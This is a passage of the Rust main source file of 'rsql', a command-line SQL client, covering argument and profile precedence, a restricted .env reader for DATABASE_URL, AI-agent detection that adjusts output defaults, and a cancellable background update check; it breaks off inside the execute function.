#![cfg_attr(doc, doc = include_str!("../README.md"))]
#![cfg_attr(
    test,
    expect(
        clippy::panic_in_result_fn,
        reason = "test assertions intentionally panic when verification fails"
    )
)]

#[macro_use]
extern crate rust_i18n;

mod error;
mod profile;
mod update;
mod version;

use crate::error::{Error, Result};
use crate::profile::{ProfileArgs, execute_profile_command};
use crate::update::{fetch_available_update, prompt_and_apply_update, should_run_update_check};
use clap::parser::ValueSource;
use clap::{ArgMatches, CommandFactory, FromArgMatches, Parser, Subcommand, ValueEnum};
use colored::Colorize;
use rsql_core::{
    AgentMode, Configuration, ConfigurationBuilder, DetectedAgent, EchoMode, OsKeystore, Profile,
    ProfileStore, SecretStore, detect_agent, parse_duration, resolve_agent_mode,
    resolve_agent_output_format,
};
use rsql_repl::commands::{ShellCommand, help, quit};
use rsql_repl::shell::{ShellArgs, ShellBuilder};
use rsql_repl::writers::{Output, StdoutWriter};
use rust_i18n::t;
use serde::Serialize;
use std::ffi::OsStr;
use std::fs::File;
use std::io::{IsTerminal, Read, Write};
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::mpsc::{self, TryRecvError};
use std::{env, fs, io};
use supports_color::Stream;
use tokio::sync::Notify;
use tracing::{Level, info, warn};

i18n!("locales", fallback = "en");

#[derive(Clone, Copy, Debug, Default, Eq, PartialEq, Serialize, ValueEnum)]
#[serde(rename_all = "kebab-case")]
enum AgentFlag {
    #[default]
    Auto,
    Yes,
    No,
}

impl From<AgentFlag> for AgentMode {
    fn from(value: AgentFlag) -> Self {
        match value {
            AgentFlag::Auto => Self::Auto,
            AgentFlag::Yes => Self::Yes,
            AgentFlag::No => Self::No,
        }
    }
}

#[derive(Clone, Debug, Default, Serialize, ValueEnum)]
#[serde(rename_all = "kebab-case")]
enum Color {
    #[default]
    Auto,
    Always,
    Never,
}

#[derive(Debug, Subcommand)]
enum Command {
    /// Manage named connection profiles and OS keystore secrets.
    Profile(ProfileArgs),
}

#[derive(Debug, Default, Parser)]
#[command(about = "A command-line SQL interface for databases, files, and cloud data sources.")]
#[expect(
    clippy::struct_field_names,
    reason = "matches clap CLI argument naming"
)]
pub(crate) struct Args {
    /// Optional management subcommand (e.g. `profile`).
    #[command(subcommand)]
    command: Option<Command>,

    /// The shell arguments.
    #[clap(flatten)]
    shell_args: ShellArgs,

    /// Override AI coding agent auto-detection (`auto`, `yes`, or `no`).
    #[arg(long, env = "RSQL_AGENT", default_value_t, value_enum)]
    agent: AgentFlag,

    /// Enable or disable color output.
    #[arg(long, env = "RSQL_COLOR", default_value_t, value_enum)]
    color: Color,

    /// Disable the update check.
    #[arg(long, env = "DISABLE_UPDATE_CHECK")]
    disable_update_check: bool,

    /// Display the version of this tool.
    #[arg(long)]
    version: bool,
}

const DEFAULT_AGENT_MAX_CELL_BYTES: usize = 4096;

#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum OverrideLayer {
    Env,
    CommandLine,
}

#[derive(Clone, Debug, Default)]
struct ArgSources {
    url: Option<ValueSource>,
    profile: Option<ValueSource>,
    format: Option<ValueSource>,
    header: Option<ValueSource>,
    footer: Option<ValueSource>,
    timer: Option<ValueSource>,
    rows: Option<ValueSource>,
    changes: Option<ValueSource>,
    limit: Option<ValueSource>,
    max_cell_bytes: Option<ValueSource>,
    bail: Option<ValueSource>,
    read_only: Option<ValueSource>,
    sql_only: Option<ValueSource>,
    timeout: Option<ValueSource>,
}

impl ArgSources {
    fn from_matches(matches: &ArgMatches) -> Self {
        Self {
            url: matches.value_source("url"),
            profile: matches.value_source("profile"),
            format: matches.value_source("format"),
            header: matches.value_source("header"),
            footer: matches.value_source("footer"),
            timer: matches.value_source("timer"),
            rows: matches.value_source("rows"),
            changes: matches.value_source("changes"),
            limit: matches.value_source("limit"),
            max_cell_bytes: matches.value_source("max_cell_bytes"),
            bail: matches.value_source("bail"),
            read_only: matches.value_source("read_only"),
            sql_only: matches.value_source("sql_only"),
            timeout: matches.value_source("timeout"),
        }
    }

    #[cfg(test)]
    const fn all_command_line() -> Self {
        let cli = Some(ValueSource::CommandLine);
        Self {
            url: cli,
            profile: cli,
            format: cli,
            header: cli,
            footer: cli,
            timer: cli,
            rows: cli,
            changes: cli,
            limit: cli,
            max_cell_bytes: cli,
            bail: cli,
            read_only: cli,
            sql_only: cli,
            timeout: cli,
        }
    }

    #[cfg(test)]
    const fn all_env() -> Self {
        let env_src = Some(ValueSource::EnvVariable);
        Self {
            url: env_src,
            profile: env_src,
            format: env_src,
            header: env_src,
            footer: env_src,
            timer: env_src,
            rows: env_src,
            changes: env_src,
            limit: env_src,
            max_cell_bytes: env_src,
            bail: env_src,
            read_only: env_src,
            sql_only: env_src,
            timeout: env_src,
        }
    }
}

const fn matches_layer(source: Option<ValueSource>, layer: OverrideLayer) -> bool {
    let is_cli = matches!(source, Some(ValueSource::CommandLine));
    match layer {
        OverrideLayer::CommandLine => is_cli,
        OverrideLayer::Env => !is_cli,
    }
}

const MAX_DOTENV_BYTES: usize = 64 * 1024;
const MAX_DOTENV_BYTES_U64: u64 = 64 * 1024;

const fn is_allowed_dotenv_key(key: &str) -> bool {
    key.eq_ignore_ascii_case("DATABASE_URL")
}

fn is_env_truthy(value: &str) -> bool {
    let trimmed = value.trim();
    trimmed.eq_ignore_ascii_case("true")
        || trimmed == "1"
        || trimmed.eq_ignore_ascii_case("yes")
        || trimmed.eq_ignore_ascii_case("on")
        || trimmed.eq_ignore_ascii_case("t")
        || trimmed.eq_ignore_ascii_case("y")
}

fn is_agent_env_active(value: &str) -> bool {
    let trimmed = value.trim();
    !trimmed.is_empty()
        && !trimmed.eq_ignore_ascii_case("no")
        && !trimmed.eq_ignore_ascii_case("false")
        && trimmed != "0"
}

fn should_load_cwd_dotenv<I, T, F>(args: I, get_env: F, detected_agent: bool) -> bool
where
    I: IntoIterator<Item = T>,
    T: AsRef<OsStr>,
    F: Fn(&str) -> Option<String>,
{
    if detected_agent {
        return false;
    }
    if get_env("DATABASE_URL").is_some_and(|value| !value.is_empty())
        || get_env("RSQL_PROFILE").is_some_and(|value| !value.is_empty())
        || get_env("RSQL_AGENT").is_some_and(|value| is_agent_env_active(&value))
        || get_env("RSQL_GLOBAL_SQL_ONLY").is_some_and(|value| is_env_truthy(&value))
        || get_env("RSQL__GLOBAL__SQL_ONLY").is_some_and(|value| is_env_truthy(&value))
        || get_env("RSQL_GLOBAL_READ_ONLY").is_some_and(|value| is_env_truthy(&value))
        || get_env("RSQL__GLOBAL__READ_ONLY").is_some_and(|value| is_env_truthy(&value))
    {
        return false;
    }
    for (index, arg) in args.into_iter().skip(1).enumerate() {
        let arg = arg.as_ref().to_string_lossy();
        if arg == "--" {
            break;
        }
        if (index == 0 && arg == "profile")
            || arg == "--profile"
            || arg.starts_with("--profile=")
            || arg.starts_with("-p")
            || arg == "--url"
            || arg.starts_with("--url=")
            || arg.starts_with("-u")
            || arg == "--agent"
            || arg.starts_with("--agent=")
            || arg == "--sql-only"
            || arg.starts_with("--sql-only=")
            || arg == "--read-only"
            || arg.starts_with("--read-only=")
        {
            return false;
        }
    }
    true
}

fn parse_dotenv_double_quoted(raw: &str) -> Option<String> {
    let mut chars = raw.chars();
    if chars.next() != Some('"') {
        return None;
    }
    let mut value = String::with_capacity(raw.len());
    let mut closed = false;
    while let Some(ch) = chars.next() {
        match ch {
            '"' => {
                closed = true;
                break;
            }
            '\\' => match chars.next()? {
                '\\' => value.push('\\'),
                '"' => value.push('"'),
                'n' => value.push('\n'),
                'r' => value.push('\r'),
                't' => value.push('\t'),
                '$' => value.push('$'),
                other => {
                    value.push('\\');
                    value.push(other);
                }
            },
            other => value.push(other),
        }
    }
    if !closed {
        return None;
    }
    let trailing = chars.as_str().trim();
    if !trailing.is_empty() && !trailing.starts_with('#') {
        return None;
    }
    Some(value)
}

fn parse_dotenv_single_quoted(raw: &str) -> Option<String> {
    let rest = raw.strip_prefix('\'')?;
    let (value, trailing) = rest.split_once('\'')?;
    let trailing = trailing.trim();
    if !trailing.is_empty() && !trailing.starts_with('#') {
        return None;
    }
    Some(value.to_string())
}

fn parse_dotenv_unquoted(raw: &str) -> String {
    let mut prev_ws = false;
    for (idx, ch) in raw.char_indices() {
        if ch == '#' && prev_ws {
            return raw
                .get(..idx)
                .map_or_else(String::new, |prefix| prefix.trim_end().to_string());
        }
        prev_ws = ch.is_ascii_whitespace();
    }
    raw.trim_end().to_string()
}

/// Parses `DATABASE_URL` from `.env` contents without performing any `$VAR` / `${VAR}`
/// environment interpolation or accepting any other environment variable key.
fn parse_dotenv_database_url(content: &str) -> Option<String> {
    let content = content.strip_prefix('\u{feff}').unwrap_or(content);
    for raw_line in content.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let line = line
            .strip_prefix("export")
            .filter(|rest| rest.starts_with(char::is_whitespace))
            .map_or(line, str::trim_start);
        let Some((key, raw_value)) = line.split_once('=') else {
            continue;
        };
        if !is_allowed_dotenv_key(key.trim()) {
            continue;
        }
        let raw_value = raw_value.trim();
        let parsed = if raw_value.starts_with('"') {
            parse_dotenv_double_quoted(raw_value)
        } else if raw_value.starts_with('\'') {
            parse_dotenv_single_quoted(raw_value)
        } else {
            Some(parse_dotenv_unquoted(raw_value))
        };
        if let Some(value) = parsed.filter(|val| !val.is_empty()) {
            return Some(value);
        }
    }
    None
}

fn read_cwd_dotenv_database_url_from_path(path: &Path) -> Option<String> {
    let metadata = fs::symlink_metadata(path).ok()?;
    if !metadata.is_file() || metadata.len() > MAX_DOTENV_BYTES_U64 {
        return None;
    }
    let file = File::open(path).ok()?;
    let mut bytes = Vec::with_capacity(usize::try_from(metadata.len()).unwrap_or(MAX_DOTENV_BYTES));
    file.take(MAX_DOTENV_BYTES_U64 + 1)
        .read_to_end(&mut bytes)
        .ok()?;
    if bytes.len() > MAX_DOTENV_BYTES {
        return None;
    }
    let content = String::from_utf8(bytes).ok()?;
    parse_dotenv_database_url(&content)
}

fn load_cwd_dotenv_database_url() -> Option<String> {
    read_cwd_dotenv_database_url_from_path(Path::new(".env"))
}

fn finish(result: Result<i32>, stderr: &mut dyn Write) -> i32 {
    match result {
        Ok(exit_code) => exit_code,
        Err(error) => {
            drop(writeln!(stderr, "Error: {error}"));
            1
        }
    }
}

fn apply_url_profile_precedence(
    args: &mut Args,
    url_source: Option<ValueSource>,
    profile_source: Option<ValueSource>,
) -> Result<()> {
    let url_from_cli = url_source == Some(ValueSource::CommandLine);
    let profile_from_cli = profile_source == Some(ValueSource::CommandLine);
    if url_from_cli && profile_from_cli {
        return Err(Error::Message(
            "Cannot specify both --url and --profile on the command line".to_string(),
        ));
    }
    if url_from_cli && args.shell_args.profile.is_some() {
        args.shell_args.profile = None;
    }
    Ok(())
}

#[cfg(test)]
fn parse_args_from<I, T>(itr: I) -> Result<Args>
where
    I: IntoIterator<Item = T>,
    T: Into<std::ffi::OsString> + Clone,
{
    let (args, _sources) = parse_args_with_sources_from(itr)?;
    Ok(args)
}

#[cfg(test)]
fn parse_args_with_sources_from<I, T>(itr: I) -> Result<(Args, ArgSources)>
where
    I: IntoIterator<Item = T>,
    T: Into<std::ffi::OsString> + Clone,
{
    let matches = Args::command().try_get_matches_from(itr)?;
    let sources = ArgSources::from_matches(&matches);
    let mut args = Args::from_arg_matches(&matches)?;
    apply_url_profile_precedence(&mut args, sources.url, sources.profile)?;
    Ok((args, sources))
}

fn main() {
    let matches = Args::command().get_matches();
    let sources = ArgSources::from_matches(&matches);
    let mut args = Args::from_arg_matches(&matches).unwrap_or_else(|error| error.exit());
    let result = match apply_url_profile_precedence(&mut args, sources.url, sources.profile) {
        Ok(()) => run(args, &sources),
        Err(error) => Err(error),
    };
    std::process::exit(finish(result, &mut io::stderr()));
}

fn run(mut args: Args, sources: &ArgSources) -> Result<i32> {
    let program_name = "rsql";
    let version = env!("CARGO_PKG_VERSION");

    if args.command.is_none() && args.version {
        let configuration = Configuration {
            program_name: program_name.to_string(),
            version: version.to_string(),
            ..Default::default()
        };
        let mut stdout = io::stdout();
        writeln!(stdout, "{}", version::full(&configuration))?;
        return Ok(0);
    }

    let detected_agent = detect_agent();
    let configuration_builder = ConfigurationBuilder::new(program_name, version).with_config();
    let stdout_supports_color = supports_color::on(Stream::Stdout).is_some();
    let stdin_is_terminal = io::stdin().is_terminal();

    if let Some(Command::Profile(profile_args)) = args.command.take() {
        let configuration = configure_from_args_with_tty(
            configuration_builder.with_theme_detection(false),
            &args,
            sources,
            None,
            detected_agent.as_ref(),
            stdout_supports_color,
            stdin_is_terminal,
        )?;
        let Some(config_dir) = configuration.config_dir.clone() else {
            return Err(Error::Message(
                "Unable to determine configuration directory: home directory is unavailable; specify --config-dir"
                    .to_string(),
            ));
        };
        let store = ProfileStore::new(config_dir, program_name);
        let keystore = OsKeystore::new();
        let mut stdout = io::stdout();
        return execute_profile_command(
            profile_args,
            &configuration,
            &store,
            &keystore,
            &mut stdout,
        );
    }

    let dotenv_database_url = if !args.version
        && should_load_cwd_dotenv(
            env::args_os(),
            |key| env::var(key).ok(),
            detected_agent.is_some(),
        ) {
        load_cwd_dotenv_database_url()
    } else {
        None
    };

    let keystore = OsKeystore::new();
    let configuration = configure_with_profile_with_tty(
        configuration_builder,
        &mut args,
        sources,
        detected_agent.as_ref(),
        stdout_supports_color,
        stdin_is_terminal,
        &keystore,
        dotenv_database_url.as_deref(),
    )?;

    if !args.version
        && args.shell_args.commands.is_empty()
        && args.shell_args.file.is_none()
        && !stdin_is_terminal
    {
        let mut buffer = String::new();
        io::stdin().read_to_string(&mut buffer)?;
        args.shell_args.commands = vec![buffer];
    }

    let output = Output::new(Box::<StdoutWriter>::default());

    let worker_threads = std::thread::available_parallelism().map_or(2, |cores| cores.get().min(2));
    let runtime = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(worker_threads)
        .enable_all()
        .build()?;
    let result = runtime.block_on(execute(args, configuration, output));
    // Detach any lingering blocking tasks (e.g. stalled DNS lookups) so CLI exit never hangs.
    runtime.shutdown_background();
    result
}

#[cfg(test)]
fn configure_with_profile(
    configuration_builder: ConfigurationBuilder,
    args: &mut Args,
    sources: &ArgSources,
    detected_agent: Option<&DetectedAgent>,
    stdout_supports_color: bool,
    keystore: &dyn SecretStore,
    dotenv_database_url: Option<&str>,
) -> Result<Configuration> {
    configure_with_profile_with_tty(
        configuration_builder,
        args,
        sources,
        detected_agent,
        stdout_supports_color,
        true,
        keystore,
        dotenv_database_url,
    )
}

#[expect(
    clippy::too_many_arguments,
    reason = "CLI startup resolution coordinates builder, args, sources, agent, TTY state, keystore, and dotenv"
)]
fn configure_with_profile_with_tty(
    configuration_builder: ConfigurationBuilder,
    args: &mut Args,
    sources: &ArgSources,
    detected_agent: Option<&DetectedAgent>,
    stdout_supports_color: bool,
    stdin_is_terminal: bool,
    keystore: &dyn SecretStore,
    dotenv_database_url: Option<&str>,
) -> Result<Configuration> {
    let profile = if let Some(profile_name) = args.shell_args.profile.clone() {
        let Some(config_dir) = configuration_builder.config_dir().map(Path::to_path_buf) else {
            return Err(Error::Message(
                "Unable to load profile: home directory is unavailable; specify --config-dir"
                    .to_string(),
            ));
        };
        let store = ProfileStore::new(config_dir, configuration_builder.program_name());
        let Some(profile) = store.get(&profile_name)? else {
            return Err(Error::Message(format!(
                "Profile '{profile_name}' not found"
            )));
        };
        let resolved_url = store.resolve_url(&profile_name, &profile, keystore)?;
        args.shell_args.url = resolved_url;
        Some(profile)
    } else {
        None
    };

    let configuration = configure_from_args_with_tty(
        configuration_builder,
        args,
        sources,
        profile.as_ref(),
        detected_agent,
        stdout_supports_color,
        stdin_is_terminal,
    )?;

    let url_explicitly_set = matches!(
        sources.url,
        Some(ValueSource::CommandLine | ValueSource::EnvVariable)
    );
    if profile.is_none()
        && !url_explicitly_set
        && !configuration.agent_mode
        && !configuration.read_only
        && !configuration.sql_only
        && let Some(dotenv_url) = dotenv_database_url
    {
        args.shell_args.url = dotenv_url.to_string();
    }

    Ok(configuration)
}

fn apply_profile_overrides(
    mut configuration_builder: ConfigurationBuilder,
    profile: &Profile,
) -> Result<ConfigurationBuilder> {
    if let Some(format) = &profile.format {
        configuration_builder = configuration_builder.with_results_format(format);
    }
    if let Some(header) = profile.header {
        configuration_builder = configuration_builder.with_results_header(header);
    }
    if let Some(footer) = profile.footer {
        configuration_builder = configuration_builder.with_results_footer(footer);
    }
    if let Some(limit) = profile.limit {
        configuration_builder = configuration_builder.with_results_limit(limit);
    }
    if let Some(max_cell_bytes) = profile.max_cell_bytes {
        configuration_builder = configuration_builder.with_results_max_cell_bytes(max_cell_bytes);
    }
    if let Some(bail_on_error) = profile.bail_on_error {
        configuration_builder = configuration_builder.with_bail_on_error(bail_on_error);
    }
    if let Some(read_only) = profile.read_only {
        configuration_builder = configuration_builder.with_read_only(read_only);
    }
    if let Some(sql_only) = profile.sql_only {
        configuration_builder = configuration_builder.with_sql_only(sql_only);
    }
    if let Some(timeout) = &profile.timeout {
        let duration = parse_duration(timeout)?;
        configuration_builder = configuration_builder.with_query_timeout(Some(duration));
    }
    Ok(configuration_builder)
}

fn apply_shell_arg_overrides(
    mut configuration_builder: ConfigurationBuilder,
    shell_args: &ShellArgs,
    sources: &ArgSources,
    layer: OverrideLayer,
) -> Result<ConfigurationBuilder> {
    if let Some(format) = shell_args
        .format
        .as_deref()
        .filter(|_| matches_layer(sources.format, layer))
    {
        configuration_builder = configuration_builder.with_results_format(format);
    }
    if let Some(header) = shell_args
        .header
        .filter(|_| matches_layer(sources.header, layer))
    {
        configuration_builder = configuration_builder.with_results_header(header);
    }
    if let Some(footer) = shell_args
        .footer
        .filter(|_| matches_layer(sources.footer, layer))
    {
        configuration_builder = configuration_builder.with_results_footer(footer);
    }
    if let Some(timer) = shell_args
        .timer
        .filter(|_| matches_layer(sources.timer, layer))
    {
        configuration_builder = configuration_builder.with_results_timer(timer);
    }
    if let Some(rows) = shell_args
        .rows
        .filter(|_| matches_layer(sources.rows, layer))
    {
        configuration_builder = configuration_builder.with_results_rows(rows);
    }
    if let Some(changes) = shell_args
        .changes
        .filter(|_| matches_layer(sources.changes, layer))
    {
        configuration_builder = configuration_builder.with_results_changes(changes);
    }
    if let Some(limit) = shell_args
        .limit
        .filter(|_| matches_layer(sources.limit, layer))
    {
        configuration_builder = configuration_builder.with_results_limit(limit);
    }
    if let Some(max_cell_bytes) = shell_args
        .max_cell_bytes
        .filter(|_| matches_layer(sources.max_cell_bytes, layer))
    {
        configuration_builder = configuration_builder.with_results_max_cell_bytes(max_cell_bytes);
    }
    if let Some(bail) = shell_args
        .bail
        .filter(|_| matches_layer(sources.bail, layer))
    {
        configuration_builder = configuration_builder.with_bail_on_error(bail);
    }
    if let Some(read_only) = shell_args
        .read_only
        .filter(|_| matches_layer(sources.read_only, layer))
    {
        configuration_builder = configuration_builder.with_read_only(read_only);
    }
    if let Some(sql_only) = shell_args
        .sql_only
        .filter(|_| matches_layer(sources.sql_only, layer))
    {
        configuration_builder = configuration_builder.with_sql_only(sql_only);
    }
    if let Some(timeout) = shell_args
        .timeout
        .as_deref()
        .filter(|_| matches_layer(sources.timeout, layer))
    {
        let duration = parse_duration(timeout)?;
        configuration_builder = configuration_builder.with_query_timeout(Some(duration));
    }
    Ok(configuration_builder)
}

fn is_highlighted_format(format: &str) -> bool {
    matches!(
        format,
        "columnar" | "html" | "json" | "jsonl" | "xml" | "yaml"
    )
}

fn should_detect_theme(
    configuration_builder: &ConfigurationBuilder,
    args: &Args,
    color: bool,
    effective_format: &str,
    is_non_interactive: bool,
) -> bool {
    if !configuration_builder.detect_theme() || args.command.is_some() || !color || args.version {
        return false;
    }

    if !is_non_interactive
        || configuration_builder.echo() != &EchoMode::Off
        || is_highlighted_format(effective_format)
    {
        return true;
    }

    if configuration_builder.sql_only() {
        return false;
    }

    if args.shell_args.file.is_some() {
        return true;
    }

    let command_identifier = configuration_builder.command_identifier();
    args.shell_args.commands.iter().any(|cmd| {
        cmd.lines()
            .any(|line| line.trim_start().starts_with(command_identifier))
    })
}

struct PreparedConfiguration {
    builder: ConfigurationBuilder,
    effective_format: String,
    agent_mode: bool,
    is_non_interactive: bool,
}

#[cfg(test)]
fn prepare_configuration_builder(
    configuration_builder: ConfigurationBuilder,
    args: &Args,
    profile: Option<&Profile>,
    detected_agent: Option<&DetectedAgent>,
    stdout_supports_color: bool,
) -> Result<PreparedConfiguration> {
    let sources = ArgSources::all_command_line();
    prepare_configuration_builder_with_tty(
        configuration_builder,
        args,
        &sources,
        profile,
        detected_agent,
        stdout_supports_color,
        true,
    )
}

fn prepare_configuration_builder_with_tty(
    mut configuration_builder: ConfigurationBuilder,
    args: &Args,
    sources: &ArgSources,
    profile: Option<&Profile>,
    detected_agent: Option<&DetectedAgent>,
    stdout_supports_color: bool,
    stdin_is_terminal: bool,
) -> Result<PreparedConfiguration> {
    let agent_mode = resolve_agent_mode(args.agent.into(), detected_agent);
    let is_non_interactive = !args.shell_args.commands.is_empty()
        || args.shell_args.file.is_some()
        || !stdin_is_terminal;
    let color = match args.color {
        Color::Auto => !agent_mode && stdout_supports_color,
        Color::Always => true,
        Color::Never => false,
    };

    configuration_builder = configuration_builder
        .with_agent_mode(agent_mode)
        .with_color(color);

    // Precedence: explicit CLI flags > profile overrides > environment variables > config > defaults.
    configuration_builder = apply_shell_arg_overrides(
        configuration_builder,
        &args.shell_args,
        sources,
        OverrideLayer::Env,
    )?;
    if let Some(profile) = profile {
        configuration_builder = apply_profile_overrides(configuration_builder, profile)?;
    }
    configuration_builder = apply_shell_arg_overrides(
        configuration_builder,
        &args.shell_args,
        sources,
        OverrideLayer::CommandLine,
    )?;

    let arg_format = args.shell_args.format.as_deref();
    let explicit_format = arg_format
        .filter(|_| matches_layer(sources.format, OverrideLayer::CommandLine))
        .or_else(|| profile?.format.as_deref())
        .or(arg_format);
    let effective_format = resolve_agent_output_format(
        explicit_format,
        agent_mode,
        args.version,
        configuration_builder.results_format(),
    );
    let needs_theme_detection = should_detect_theme(
        &configuration_builder,
        args,
        color,
        effective_format.as_str(),
        is_non_interactive,
    );
    configuration_builder = configuration_builder.with_theme_detection(needs_theme_detection);

    Ok(PreparedConfiguration {
        builder: configuration_builder,
        effective_format,
        agent_mode,
        is_non_interactive,
    })
}

#[cfg(test)]
fn configure_from_args(
    configuration_builder: ConfigurationBuilder,
    args: &Args,
    sources: &ArgSources,
    profile: Option<&Profile>,
    detected_agent: Option<&DetectedAgent>,
    stdout_supports_color: bool,
) -> Result<Configuration> {
    configure_from_args_with_tty(
        configuration_builder,
        args,
        sources,
        profile,
        detected_agent,
        stdout_supports_color,
        true,
    )
}

fn configure_from_args_with_tty(
    configuration_builder: ConfigurationBuilder,
    args: &Args,
    sources: &ArgSources,
    profile: Option<&Profile>,
    detected_agent: Option<&DetectedAgent>,
    stdout_supports_color: bool,
    stdin_is_terminal: bool,
) -> Result<Configuration> {
    let prepared = prepare_configuration_builder_with_tty(
        configuration_builder,
        args,
        sources,
        profile,
        detected_agent,
        stdout_supports_color,
        stdin_is_terminal,
    )?;

    let mut configuration = prepared.builder.try_build()?;
    configuration.results_format = prepared.effective_format;
    let explicit_bail = args
        .shell_args
        .bail
        .filter(|_| matches_layer(sources.bail, OverrideLayer::CommandLine))
        .or_else(|| profile?.bail_on_error)
        .or(args.shell_args.bail);
    if explicit_bail.is_none() && (prepared.agent_mode || prepared.is_non_interactive) {
        configuration.bail_on_error = true;
    }
    let explicit_footer = args
        .shell_args
        .footer
        .filter(|_| matches_layer(sources.footer, OverrideLayer::CommandLine))
        .or_else(|| profile?.footer)
        .or(args.shell_args.footer);
    if explicit_footer.is_none() && prepared.agent_mode {
        configuration.results_footer = false;
    }
    let explicit_max_cell_bytes = args
        .shell_args
        .max_cell_bytes
        .filter(|_| matches_layer(sources.max_cell_bytes, OverrideLayer::CommandLine))
        .or_else(|| profile?.max_cell_bytes)
        .or(args.shell_args.max_cell_bytes);
    if explicit_max_cell_bytes.is_none()
        && prepared.agent_mode
        && configuration.results_max_cell_bytes == 0
    {
        configuration.results_max_cell_bytes = DEFAULT_AGENT_MAX_CELL_BYTES;
    }
    Ok(configuration)
}

#[derive(Debug)]
struct BackgroundUpdateCheck<T = axoupdater::AxoUpdater> {
    result_rx: mpsc::Receiver<Result<Option<T>>>,
    cancelled: Arc<AtomicBool>,
    cancel: Arc<Notify>,
}

impl BackgroundUpdateCheck<axoupdater::AxoUpdater> {
    fn start(configuration: Configuration) -> Option<Self> {
        configuration.config_dir.as_ref()?;
        Self::start_with(
            move || should_run_update_check(&configuration),
            fetch_available_update,
        )
    }
}

impl<T: Send + 'static> BackgroundUpdateCheck<T> {
    /// Runs the weekly update check on a dedicated OS thread with its own `current_thread`
    /// Tokio runtime and thread-local progress suppression.
    ///
    /// Keeping the check (and every detached `reqwest`/`hyper`/`h2` connection task it spawns)
    /// on a single suppressed thread ensures its tracing spans can never render progress bars
    /// onto stderr during `connect()`, interactive `readline()`, or foreground SQL queries, while
    /// still allowing file logging. Dropping the guard cancels the task and shuts down the
    /// thread's runtime in the background so stalled DNS lookups never block CLI exit.
    fn start_with<Pre, Fut, F>(precheck: Pre, task: F) -> Option<Self>
    where
        Pre: FnOnce() -> Result<bool> + Send + 'static,
        Fut: Future<Output = Result<Option<T>>>,
        F: FnOnce() -> Fut + Send + 'static,
    {
        let (result_tx, result_rx) = mpsc::channel();
        let cancelled = Arc::new(AtomicBool::new(false));
        let cancel = Arc::new(Notify::new());
        let thread_cancelled = Arc::clone(&cancelled);
        let thread_cancel = Arc::clone(&cancel);

        let spawn_result = std::thread::Builder::new()
            .name("rsql-update-check".to_string())
            .spawn(move || {
                if let Some(result) =
                    Self::run_worker(&thread_cancelled, &thread_cancel, precheck, task)
                {
                    drop(result_tx.send(result));
                }
            });

        Self {
            result_rx,
            cancelled,
            cancel,
        }
        .started(spawn_result)
    }

    fn started(self, spawn_result: io::Result<std::thread::JoinHandle<()>>) -> Option<Self> {
        match spawn_result {
            Ok(_handle) => Some(self),
            Err(error) => {
                warn!("Failed to spawn update check thread: {error}");
                None
            }
        }
    }

    fn run_worker<Fut>(
        cancelled: &AtomicBool,
        cancel: &Notify,
        precheck: impl FnOnce() -> Result<bool>,
        task: impl FnOnce() -> Fut,
    ) -> Option<Result<Option<T>>>
    where
        Fut: Future<Output = Result<Option<T>>>,
    {
        let _progress_guard = rsql_core::suppress_local_progress();
        if cancelled.load(Ordering::Acquire) {
            return None;
        }
        match precheck() {
            Ok(false) => Some(Ok(None)),
            Err(error) => Some(Err(error)),
            Ok(true) if cancelled.load(Ordering::Acquire) => None,
            Ok(true) => {
                let runtime = tokio::runtime::Builder::new_current_thread()
                    .enable_all()
                    .build();
                Self::run_task(runtime, cancelled, cancel, task)
            }
        }
    }

    // Cancellation suppresses the channel send. A runtime failure is reported
    // just like an error returned by the update task.
    fn run_task<Fut>(
        runtime: io::Result<tokio::runtime::Runtime>,
        cancelled: &AtomicBool,
        cancel: &Notify,
        task: impl FnOnce() -> Fut,
    ) -> Option<Result<Option<T>>>
    where
        Fut: Future<Output = Result<Option<T>>>,
    {
        let runtime = match runtime {
            Ok(runtime) => runtime,
            Err(error) => return Some(Err(error.into())),
        };
        let output = runtime.block_on(async {
            let notified = cancel.notified();
            let mut notified = std::pin::pin!(notified);
            notified.as_mut().enable();
            if cancelled.load(Ordering::Acquire) {
                return None;
            }
            tokio::select! {
                biased;
                () = &mut notified => None,
                res = task() => Some(res),
            }
        });
        runtime.shutdown_background();
        output
    }
}

impl<T> BackgroundUpdateCheck<T> {
    fn try_take_ready(&self) -> Option<Result<Option<T>>> {
        match self.result_rx.try_recv() {
            Ok(result) => Some(result),
            Err(TryRecvError::Empty) => None,
            Err(TryRecvError::Disconnected) => {
                warn!("Update check task failed");
                None
            }
        }
    }
}

impl<T> Drop for BackgroundUpdateCheck<T> {
    fn drop(&mut self) {
        self.cancelled.store(true, Ordering::Release);
        self.cancel.notify_one();
    }
}

async fn finish_update_check_with<T, F, Fut>(
    update_check: Option<BackgroundUpdateCheck<T>>,
    can_prompt: bool,
    apply: F,
) where
    F: FnOnce(T) -> Fut,
    Fut: Future<Output = Result<()>>,
{
    if !can_prompt {
        drop(update_check);
        return;
    }
    // Dropping `check` right after `try_take_ready()` cancels an unfinished check immediately.
    let Some(result) = update_check.and_then(|check| check.try_take_ready()) else {
        return;
    };
    match result {
        Ok(Some(updater)) => {
            if let Err(error) = apply(updater).await {
                warn!("Failed to apply update: {error}");
            }
        }
        Ok(None) => {}
        Err(error) => {
            warn!("Failed to check for newer version: {error}");
        }
    }
}

async fn finish_update_check(
    update_check: Option<BackgroundUpdateCheck>,
    configuration: &Configuration,
    can_prompt: bool,
) {
    finish_update_check_with(update_check, can_prompt, |mut updater| async move {
        prompt_and_apply_update(&mut updater, configuration, &mut io::stderr()).await
    })
    .await;
}

fn start_interactive_session(
    args: &Args,
    configuration: &Configuration,
    full_version: &str,
    can_prompt: bool,
    output: &mut dyn Write,
) -> Result<Option<BackgroundUpdateCheck>> {
    welcome_message(configuration, full_version, output)?;
    if args.disable_update_check || configuration.read_only || configuration.sql_only || !can_prompt
    {
        return Ok(None);
    }
    Ok(BackgroundUpdateCheck::start(configuration.clone()))
}

fn log_version_event(full_version: Option<&str>, event: &str) {
    if let Some(version) = full_version {
        info!("{version} {event}");
    }
}

pub(crate) async fn execute(
    args: Args,
    configuration: Configuration,
    mut output: Output,
) -> Result<i32> {
    if args.version {
        let version = version::full(&configuration);
        log_version_event(Some(version.as_str()), "initialized");
        writeln!(output, "{version}")?;
        log_version_event(Some(version.as_str()), "completed");
        return Ok(0);
    }

    let is_interactive = !configuration.agent_mode
